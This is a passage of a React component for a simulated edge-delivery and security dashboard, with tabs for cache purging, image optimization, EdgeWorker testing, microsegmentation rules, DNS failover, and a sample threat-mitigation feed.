                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">Edge Delivery & Fast Purge Console</h3>
                  <p className="text-xs text-slate-500">Sub-5-second global cache invalidation across all 4,218 edge POPs worldwide.</p>
                </div>
                <div className="text-xs font-mono text-emerald-600 dark:text-emerald-400 font-bold">Fast Purge v3 Engine</div>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
                {/* Purge Form */}
                <div className="lg:col-span-5 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Invalidate Cache</span>
                    <div className="flex gap-2">
                      {(['url', 'tag', 'cpcode'] as const).map((t) => (
                        <button
                          key={t}
                          onClick={() => setPurgeType(t)}
                          className={`px-2 py-1 rounded text-[11px] font-bold uppercase transition-colors ${
                            purgeType === t
                              ? 'bg-indigo-600 text-white'
                              : 'bg-slate-100 dark:bg-slate-800 text-slate-600 dark:text-slate-300'
                          }`}
                        >
                          {t}
                        </button>
                      ))}
                    </div>
                  </div>

                  <div>
                    <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">
                      {purgeType === 'url' ? 'Target URLs (one per line)' : purgeType === 'tag' ? 'Cache Tags (one per line)' : 'CP Codes (e.g. 102931)'}
                    </label>
                    <textarea
                      value={purgeTargets}
                      onChange={(e) => setPurgeTargets(e.target.value)}
                      rows={4}
                      className="w-full p-3 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 font-mono text-xs focus:outline-none focus:ring-2 focus:ring-indigo-500"
                    />
                  </div>

                  <div className="flex items-center justify-between">
                    <span className="text-xs font-semibold text-slate-700 dark:text-slate-300">Target Network</span>
                    <div className="flex gap-2">
                      {(['production', 'staging'] as const).map((net) => (
                        <button
                          key={net}
                          onClick={() => setPurgeNetwork(net)}
                          className={`px-3 py-1 rounded-lg text-xs font-bold transition-colors ${
                            purgeNetwork === net
                              ? 'bg-slate-900 dark:bg-white text-white dark:text-slate-900'
                              : 'bg-slate-100 dark:bg-slate-800 text-slate-600 dark:text-slate-300'
                          }`}
                        >
                          {net === 'production' ? 'Production (4,218 POPs)' : 'Staging (180 POPs)'}
                        </button>
                      ))}
                    </div>
                  </div>

                  {lastPurgeMessage && (
                    <div className="p-3 rounded-xl bg-emerald-50 dark:bg-emerald-950/40 border border-emerald-200 dark:border-emerald-800 text-emerald-800 dark:text-emerald-300 text-xs font-semibold flex items-center gap-2">
                      <CheckCircle2 className="w-4 h-4 shrink-0" />
                      <span>{lastPurgeMessage}</span>
                    </div>
                  )}

                  <button
                    onClick={handleRunPurge}
                    disabled={isPurging}
                    className="w-full py-2.5 rounded-xl bg-indigo-600 hover:bg-indigo-500 text-white text-xs font-bold flex items-center justify-center gap-2 transition-colors disabled:opacity-50"
                  >
                    {isPurging ? <RefreshCw className="w-3.5 h-3.5 animate-spin" /> : <Flame className="w-3.5 h-3.5" />}
                    <span>{isPurging ? 'Propagating Globally...' : 'Execute Fast Purge'}</span>
                  </button>
                </div>

                {/* Purge Audit History */}
                <div className="lg:col-span-7 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Purge Execution Log</span>
                    <span className="text-xs text-slate-400 font-mono">SLA: &lt; 5.0 Seconds</span>
                  </div>

                  <div className="overflow-x-auto">
                    <table className="w-full text-xs text-left">
                      <thead>
                        <tr className="border-b border-slate-200 dark:border-slate-800 text-slate-400 font-semibold">
                          <th className="py-2 font-mono">Purge ID</th>
                          <th className="py-2">Type</th>
                          <th className="py-2">Targets</th>
                          <th className="py-2 font-mono">Latency</th>
                          <th className="py-2">Status</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-slate-100 dark:divide-slate-800">
                        {purgeHistory.map((rec) => (
                          <tr key={rec.purgeId} className="hover:bg-slate-50 dark:hover:bg-slate-800/50">
                            <td className="py-2.5 font-mono font-bold text-indigo-600 dark:text-indigo-400">{rec.purgeId}</td>
                            <td className="py-2.5 uppercase font-semibold text-[11px] text-slate-500">{rec.type}</td>
                            <td className="py-2.5 max-w-[200px] truncate font-mono text-slate-700 dark:text-slate-300" title={rec.targets.join(', ')}>
                              {rec.targets.join(', ')}
                            </td>
                            <td className="py-2.5 font-mono tabular-nums text-emerald-600 dark:text-emerald-400">{rec.latencyMs}ms</td>
                            <td className="py-2.5">
                              <span className="inline-flex items-center gap-1 text-[11px] font-bold text-emerald-600 dark:text-emerald-400">
                                <CheckCircle2 className="w-3 h-3" />
                                {rec.status}
                              </span>
                            </td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>
              </div>

              {/* Image & Video Manager (IVM) Section */}
              <div className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                <div className="flex items-center justify-between">
                  <div className="flex items-center gap-2">
                    <Sliders className="w-4 h-4 text-indigo-600" />
                    <h4 className="font-bold text-sm text-slate-900 dark:text-slate-100">Image & Video Manager (IVM) Engine</h4>
                  </div>
                  <span className="text-xs text-indigo-600 dark:text-indigo-400 font-semibold font-mono">Dynamic Format Negotiation</span>
                </div>

                <div className="grid grid-cols-1 md:grid-cols-3 gap-6 pt-2">
                  <div>
                    <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">
                      Adaptive Format (Client Content-Type)
                    </label>
                    <select
                      value={ivmFormat}
                      onChange={(e) => setIvmFormat(e.target.value as any)}
                      className="w-full px-3 py-2 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 text-xs font-mono"
                    >
                      <option value="auto-avif">Auto AVIF (Next-Gen 65% Savings)</option>
                      <option value="auto-webp">Auto WebP (Universal 45% Savings)</option>
                      <option value="jpeg">Standard Progressive JPEG</option>
                    </select>
                  </div>

                  <div>
                    <div className="flex justify-between text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">
                      <span>Perceptual Quality Index</span>
                      <span className="font-mono">{ivmQuality}%</span>
                    </div>
                    <input
                      type="range"
                      min="50"
                      max="100"
                      value={ivmQuality}
                      onChange={(e) => setIvmQuality(Number(e.target.value))}
                      className="w-full accent-indigo-600"
                    />
                  </div>

                  <div>
                    <div className="flex justify-between text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">
                      <span>Max Viewport Constraint</span>
                      <span className="font-mono">{ivmWidth}px</span>
                    </div>
                    <input
                      type="range"
                      min="320"
                      max="3840"
                      step="80"
                      value={ivmWidth}
                      onChange={(e) => setIvmWidth(Number(e.target.value))}
                      className="w-full accent-indigo-600"
                    />
                  </div>
                </div>

                <div className="p-4 rounded-2xl bg-indigo-50/60 dark:bg-indigo-950/30 border border-indigo-100 dark:border-indigo-900 flex flex-col md:flex-row items-center justify-between gap-4 text-xs">
                  <div>
                    <span className="font-bold text-slate-900 dark:text-slate-100">Simulated Offload & Compression Metric:</span>
                    <span className="text-slate-600 dark:text-slate-300 ml-2">
                      Original asset 2.4 MB transformed to ~{Math.round(2400 * (1 - (ivmFormat === 'auto-avif' ? 0.65 : 0.45) * (ivmQuality / 100)))} KB.
                    </span>
                  </div>
                  <div className="font-mono font-bold text-emerald-600 dark:text-emerald-400 whitespace-nowrap">
                    ~{Math.round(((ivmFormat === 'auto-avif' ? 0.65 : 0.45) * (ivmQuality / 100)) * 100)}% Bandwidth Saved
                  </div>
                </div>
              </div>
            </div>
          )}

          {/* TAB 5: COMPUTE & EDGEWORKERS */}
          {activeTab === 'compute' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">EdgeWorkers & Distributed Cloud Compute</h3>
                  <p className="text-xs text-slate-500">Run micro-logic and EdgeKV lookups at sub-millisecond edge latency without cold starts.</p>
                </div>
                <div className="text-xs font-mono text-indigo-600 dark:text-indigo-400 font-bold">V8 Isolate Engine</div>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
                {/* Code Editor */}
                <div className="lg:col-span-7 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold uppercase tracking-wider text-slate-500">EdgeWorker JavaScript Handler</span>
                    <div className="flex gap-2">
                      {(['onClientRequest', 'onClientResponse'] as const).map((evt) => (
                        <button
                          key={evt}
                          onClick={() => setWorkerEvent(evt)}
                          className={`px-2 py-1 rounded text-[11px] font-mono font-bold ${
                            workerEvent === evt
                              ? 'bg-indigo-600 text-white'
                              : 'bg-slate-100 dark:bg-slate-800 text-slate-600 dark:text-slate-300'
                          }`}
                        >
                          {evt}
                        </button>
                      ))}
                    </div>
                  </div>

                  <textarea
                    value={workerCode}
                    onChange={(e) => setWorkerCode(e.target.value)}
                    rows={12}
                    className="w-full p-4 rounded-2xl bg-slate-950 text-emerald-400 font-mono text-xs focus:outline-none focus:ring-2 focus:ring-indigo-500"
                  />

                  <div className="flex items-center justify-between pt-2">
                    <span className="text-xs text-slate-400 font-mono">EdgeKV Storage: Connected</span>
                    <button
                      onClick={handleExecuteWorker}
                      disabled={isExecutingWorker}
                      className="px-5 py-2.5 rounded-xl bg-indigo-600 hover:bg-indigo-500 text-white text-xs font-bold flex items-center gap-2 transition-colors disabled:opacity-50"
                    >
                      {isExecutingWorker ? <RefreshCw className="w-3.5 h-3.5 animate-spin" /> : <Play className="w-3.5 h-3.5" />}
                      <span>{isExecutingWorker ? 'Executing in Edge V8...' : 'Run EdgeWorker Test'}</span>
                    </button>
                  </div>
                </div>

                {/* Execution Results & Headers */}
                <div className="lg:col-span-5 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Execution Output</span>

                  {workerResult ? (
                    <div className="space-y-4 text-xs font-mono">
                      <div className="p-3 rounded-xl bg-slate-50 dark:bg-slate-800/60 border border-slate-200 dark:border-slate-700 flex justify-between">
                        <div>
                          <span className="text-slate-400 text-[11px]">Execution Time</span>
                          <div className="font-bold text-indigo-600 dark:text-indigo-400">{workerResult.executionDurationMicros} µs</div>
                        </div>
                        <div>
                          <span className="text-slate-400 text-[11px]">EdgeKV Reads</span>
                          <div className="font-bold text-emerald-600 dark:text-emerald-400">{workerResult.edgeKvReads}</div>
                        </div>
                        <div>
                          <span className="text-slate-400 text-[11px]">HTTP Status</span>
                          <div className="font-bold text-slate-900 dark:text-white">{workerResult.simulatedStatus}</div>
                        </div>
                      </div>

                      <div>
                        <span className="font-bold text-slate-700 dark:text-slate-300 block mb-1">Execution Pipeline Logs</span>
                        <div className="p-3 rounded-xl bg-slate-950 text-slate-300 space-y-1 text-[11px]">
                          {workerResult.executionLogs.map((log, i) => (
                            <div key={i}>{log}</div>
                          ))}
                        </div>
                      </div>

                      <div>
                        <span className="font-bold text-slate-700 dark:text-slate-300 block mb-1">Modified Outgoing Headers</span>
                        <div className="p-3 rounded-xl bg-slate-50 dark:bg-slate-800 text-[11px] space-y-1">
                          {Object.entries(workerResult.modifiedHeaders).map(([k, v]) => (
                            <div key={k} className="flex justify-between">
                              <span className="text-slate-400">{k}:</span>
                              <span className="text-slate-900 dark:text-slate-100 font-bold truncate max-w-[160px]">{v}</span>
                            </div>
                          ))}
                        </div>
                      </div>
                    </div>
                  ) : (
                    <div className="py-20 text-center text-slate-400 space-y-2">
                      <Cpu className="w-10 h-10 mx-auto opacity-30" />
                      <p className="text-sm">Click 'Run EdgeWorker Test' to view real-time headers and logs.</p>
                    </div>
                  )}
                </div>
              </div>
            </div>
          )}

          {/* TAB 6: ZERO TRUST & MICROSEGMENTATION */}
          {activeTab === 'zerotrust' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">Zero Trust (EAA) & Microsegmentation (Guardicore)</h3>
                  <p className="text-xs text-slate-500">Software-defined process-level isolation and blast-radius containment across enterprise infrastructure.</p>
                </div>
                <div className="text-xs font-mono text-emerald-600 dark:text-emerald-400 font-bold">Policy Status: Enforcing</div>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
                {/* Visual Topology Diagram */}
                <div className="lg:col-span-7 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-6 shadow-sm">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Infrastructure Tier Map</span>
                    <span className="text-xs font-mono text-slate-400">Policy: Default-Deny Lateral</span>
                  </div>

                  <div className="grid grid-cols-3 gap-4 text-center">
                    {/* Tier 1: DMZ / Web */}
                    <div className="p-4 rounded-2xl bg-indigo-50/60 dark:bg-indigo-950/40 border border-indigo-200 dark:border-indigo-800 space-y-2">
                      <Globe className="w-6 h-6 mx-auto text-indigo-600 dark:text-indigo-400" />
                      <div className="font-bold text-xs">Public Edge DMZ</div>
                      <div className="text-[10px] text-slate-500 font-mono">Port 443 / 80 Only</div>
                      <span className="inline-block px-2 py-0.5 rounded text-[10px] font-bold bg-emerald-100 text-emerald-700">Healthy</span>
                    </div>

                    {/* Tier 2: App Tier */}
                    <div className={`p-4 rounded-2xl border transition-all space-y-2 ${
                      quarantineAppNode
                        ? 'bg-rose-50 dark:bg-rose-950/40 border-rose-400 text-rose-800'
                        : 'bg-slate-50 dark:bg-slate-800/60 border-slate-200 dark:border-slate-700'
                    }`}>
                      <Server className="w-6 h-6 mx-auto text-slate-600 dark:text-slate-300" />
                      <div className="font-bold text-xs">Application Tier</div>
                      <div className="text-[10px] text-slate-500 font-mono">Internal RPC 50051</div>
                      <span className={`inline-block px-2 py-0.5 rounded text-[10px] font-bold ${
                        quarantineAppNode ? 'bg-rose-200 text-rose-800' : 'bg-indigo-100 text-indigo-700'
                      }`}>
                        {quarantineAppNode ? 'QUARANTINED' : 'Encrypted Mesh'}
                      </span>
                    </div>

                    {/* Tier 3: Database & Vault */}
                    <div className={`p-4 rounded-2xl border transition-all space-y-2 ${
                      isolateDatabase
                        ? 'bg-emerald-50/60 dark:bg-emerald-950/40 border-emerald-300 dark:border-emerald-800'
                        : 'bg-amber-50 dark:bg-amber-950/40 border-amber-300'
                    }`}>
                      <Database className="w-6 h-6 mx-auto text-emerald-600 dark:text-emerald-400" />
                      <div className="font-bold text-xs">Postgres / Core Vault</div>
                      <div className="text-[10px] text-slate-500 font-mono">Port 5432 Isolated</div>
                      <span className="inline-block px-2 py-0.5 rounded text-[10px] font-bold bg-emerald-100 text-emerald-700">
                        {isolateDatabase ? 'Isolated' : 'Warning: Open'}
                      </span>
                    </div>
                  </div>

                  <div className="p-4 rounded-2xl bg-slate-950 text-slate-200 font-mono text-xs space-y-1">
                    <div className="text-slate-400">// Active Microsegmentation Ruleset</div>
                    <div className="text-emerald-400">RULE 101: ALLOW tcp/443 FROM public_internet TO dmz_web</div>
                    <div className="text-emerald-400">RULE 102: ALLOW grpc/50051 FROM dmz_web TO app_tier WITH mTLS</div>
                    <div className={isolateDatabase ? "text-emerald-400" : "text-amber-400"}>
                      RULE 103: {isolateDatabase ? "DENY ALL FROM dmz_web TO database_vault" : "ALLOW FROM dmz_web (UNSAFE)"}
                    </div>
                    <div className={blockSmbRdp ? "text-emerald-400" : "text-rose-400"}>
                      RULE 104: {blockSmbRdp ? "DROP LATERAL tcp/445, tcp/3389 (Ransomware Containment)" : "LATERAL PORTS OPEN"}
                    </div>
                  </div>
                </div>

                {/* Policy Control Panel */}
                <div className="lg:col-span-5 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <h4 className="text-xs font-bold uppercase tracking-wider text-slate-500">Containment Controls</h4>

                  <div className="space-y-3">
                    <label className="flex items-center justify-between p-3.5 rounded-2xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 cursor-pointer">
                      <div>
                        <div className="text-xs font-bold text-slate-900 dark:text-slate-100">Strict Database Isolation</div>
                        <div className="text-[11px] text-slate-500">Blocks any direct access from DMZ / public web tiers</div>
                      </div>
                      <input
                        type="checkbox"
                        checked={isolateDatabase}
                        onChange={(e) => setIsolateDatabase(e.target.checked)}
                        className="rounded text-indigo-600 focus:ring-indigo-500 w-4 h-4"
                      />
                    </label>

                    <label className="flex items-center justify-between p-3.5 rounded-2xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 cursor-pointer">
                      <div>
                        <div className="text-xs font-bold text-slate-900 dark:text-slate-100">Block SMB & RDP Lateral Moves</div>
                        <div className="text-[11px] text-slate-500">Prevents lateral spread of worms and ransomware</div>
                      </div>
                      <input
                        type="checkbox"
                        checked={blockSmbRdp}
                        onChange={(e) => setBlockSmbRdp(e.target.checked)}
                        className="rounded text-indigo-600 focus:ring-indigo-500 w-4 h-4"
                      />
                    </label>

                    <label className="flex items-center justify-between p-3.5 rounded-2xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 cursor-pointer">
                      <div>
                        <div className="text-xs font-bold text-rose-600 dark:text-rose-400">Emergency Node Quarantine</div>
                        <div className="text-[11px] text-slate-500">Instantly isolates compromised workloads from VPC</div>
                      </div>
                      <input
                        type="checkbox"
                        checked={quarantineAppNode}
                        onChange={(e) => setQuarantineAppNode(e.target.checked)}
                        className="rounded text-rose-600 focus:ring-rose-500 w-4 h-4"
                      />
                    </label>
                  </div>

                  <div className="p-4 rounded-2xl bg-slate-50 dark:bg-slate-800 text-xs space-y-1">
                    <span className="text-slate-500">Enterprise Application Access (EAA) Posture:</span>
                    <p className="font-semibold text-slate-800 dark:text-slate-200">
                      100% of corporate users routed through identity-aware proxy with device health checking.
                    </p>
                  </div>
                </div>
              </div>
            </div>
          )}

          {/* TAB 7: EDGE DNS & GTM */}
          {activeTab === 'gtm' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">Edge DNS & Global Traffic Management (GTM)</h3>
                  <p className="text-xs text-slate-500">Authoritative Anycast DNS with real-time latency-based multi-datacenter failover.</p>
                </div>
                <button
                  onClick={handleProbeGtm}
                  disabled={isProbingGtm}
                  className="px-3 py-1.5 rounded-lg bg-indigo-600 hover:bg-indigo-500 text-white text-xs font-bold flex items-center gap-1.5 transition-colors"
                >
                  <RefreshCw className={`w-3.5 h-3.5 ${isProbingGtm ? 'animate-spin' : ''}`} />
                  <span>Probe Multi-DC Health</span>
                </button>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                {[
                  { id: 'dc-mum', name: 'Mumbai Primary (NIXI Central)', ip: '103.112.210.14', latency: '12ms', weight: '60%', status: 'NOMINAL' },
                  { id: 'dc-del', name: 'Delhi DR Node (Okhla Edge)', ip: '103.112.212.88', latency: '16ms', weight: '30%', status: 'NOMINAL' },
                  { id: 'dc-blr', name: 'Bengaluru Edge (Whitefield)', ip: '103.112.214.33', latency: '14ms', weight: '10%', status: 'NOMINAL' },
                ].map((dc) => (
                  <div key={dc.id} className="bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-3 shadow-sm">
                    <div className="flex items-center justify-between">
                      <span className="font-bold text-sm text-slate-900 dark:text-slate-100">{dc.name}</span>
                      <span className="px-2 py-0.5 rounded text-[10px] font-bold bg-emerald-100 dark:bg-emerald-950 text-emerald-700 dark:text-emerald-400 font-mono">
                        {dc.status}
                      </span>
                    </div>
                    <div className="text-xs font-mono text-slate-500">VIP: {dc.ip}</div>
                    <div className="grid grid-cols-2 gap-2 pt-2 border-t border-slate-100 dark:border-slate-800 text-xs font-mono">
                      <div>
                        <span className="text-slate-400 text-[10px] block">Probe Latency</span>
                        <span className="font-bold text-indigo-600 dark:text-indigo-400">{dc.latency}</span>
                      </div>
                      <div>
                        <span className="text-slate-400 text-[10px] block">GTM Weight</span>
                        <span className="font-bold text-slate-900 dark:text-slate-100">{dc.weight}</span>
                      </div>
                    </div>
                  </div>
                ))}
              </div>

              {gtmResult && (
                <div className="p-6 rounded-3xl bg-slate-900 text-white font-mono text-xs space-y-2">
                  <div className="flex items-center justify-between">
                    <span className="text-indigo-400 font-bold">GTM Health Telemetry ({gtmResult.domain})</span>
                    <span className="text-emerald-400">{gtmResult.gtmStatus}</span>
                  </div>
                  <div className="text-slate-300">Routing Policy: {gtmResult.gtmRoutingMode}</div>
                  <div className="grid grid-cols-3 gap-4 pt-2">
                    {gtmResult.datacenters.map((d) => (
                      <div key={d.id} className="p-3 rounded-xl bg-slate-800/60 border border-slate-700">
                        <div className="font-bold">{d.name}</div>
                        <div className="text-slate-400">Latency: {d.latencyMs}ms</div>
                        <div className="text-slate-400">Connections: {d.activeConnections.toLocaleString()}</div>
                      </div>
                    ))}
                  </div>
                </div>
              )}
            </div>
          )}

          {/* TAB 8: LIVE TELEMETRY & ATTACK FEED */}
          {activeTab === 'analytics' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">Live Global Edge Telemetry</h3>
                  <p className="text-xs text-slate-500">Real-time edge QPS, mitigation events, and CDN origin bandwidth offload.</p>
                </div>
                <div className="flex items-center gap-2 text-xs font-mono text-slate-400">
                  <span className="w-2 h-2 rounded-full bg-emerald-500 animate-pulse"></span>
                  <span>Streaming Live</span>
                </div>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
                <div className="lg:col-span-8 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Real-Time Threat Mitigation Feed</span>
                  <div className="overflow-x-auto">
                    <table className="w-full text-xs text-left">
                      <thead>
                        <tr className="border-b border-slate-200 dark:border-slate-800 text-slate-400 font-semibold">
                          <th className="py-2">Time</th>
                          <th className="py-2">Vector</th>
                          <th className="py-2">Source IP</th>
                          <th className="py-2">Target Host</th>
                          <th className="py-2">Action</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-slate-100 dark:divide-slate-800 font-mono">
                        {[
                          { time: '13:04:12', vector: 'SYN Flood DDoS', ip: '45.142.214.12', host: 'api.bcloudai.in', action: 'Prolexic Scrubbed (0s)' },
                          { time: '13:04:09', vector: 'SQLi (CRS-942100)', ip: '185.220.101.4', host: 'auth.bcloudai.in', action: 'WAF Denied (403)' },
                          { time: '13:03:55', vector: 'Credential Stuffer', ip: '194.26.29.112', host: 'login.bcloudai.in', action: 'PoW Challenged' },
                          { time: '13:03:41', vector: 'XSS Injection', ip: '109.237.103.8', host: 'cdn.bcloudai.in', action: 'WAF Filtered' },
                          { time: '13:03:22', vector: 'Ransomware SMB Move', ip: '10.240.12.88', host: 'db-vault.internal', action: 'Guardicore Blocked' },
                        ].map((evt, idx) => (
                          <tr key={idx} className="hover:bg-slate-50 dark:hover:bg-slate-800/50">
                            <td className="py-2.5 text-slate-400">{evt.time}</td>
                            <td className="py-2.5 font-bold text-slate-800 dark:text-slate-200">{evt.vector}</td>
                            <td className="py-2.5 text-slate-500">{evt.ip}</td>
                            <td className="py-2.5 text-indigo-600 dark:text-indigo-400">{evt.host}</td>
                            <td className="py-2.5 text-emerald-600 dark:text-emerald-400 font-bold">{evt.action}</td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>

                <div className="lg:col-span-4 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Sovereign Compliance Index</span>
                  <div className="space-y-3 text-xs">
                    <div className="p-3 rounded-xl bg-slate-50 dark:bg-slate-800 flex justify-between items-center">
                      <span>CERT-In Cyber Directive</span>
                      <span className="font-bold text-emerald-600 font-mono">100% Compliant</span>
                    </div>
                    <div className="p-3 rounded-xl bg-slate-50 dark:bg-slate-800 flex justify-between items-center">
                      <span>DPDP Act 2023 Data Residency</span>
                      <span className="font-bold text-emerald-600 font-mono">In-Country</span>
                    </div>
                    <div className="p-3 rounded-xl bg-slate-50 dark:bg-slate-800 flex justify-between items-center">
                      <span>ISO 27001 / SOC 2 Type II</span>
                      <span className="font-bold text-emerald-600 font-mono">Certified</span>
                    </div>
                    <div className="p-3 rounded-xl bg-slate-50 dark:bg-slate-800 flex justify-between items-center">
                      <span>PCI-DSS Level 1 Gateway</span>
                      <span className="font-bold text-emerald-600 font-mono">Enforced</span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          )}
        </div>
      </main>
    </div>
  );
};
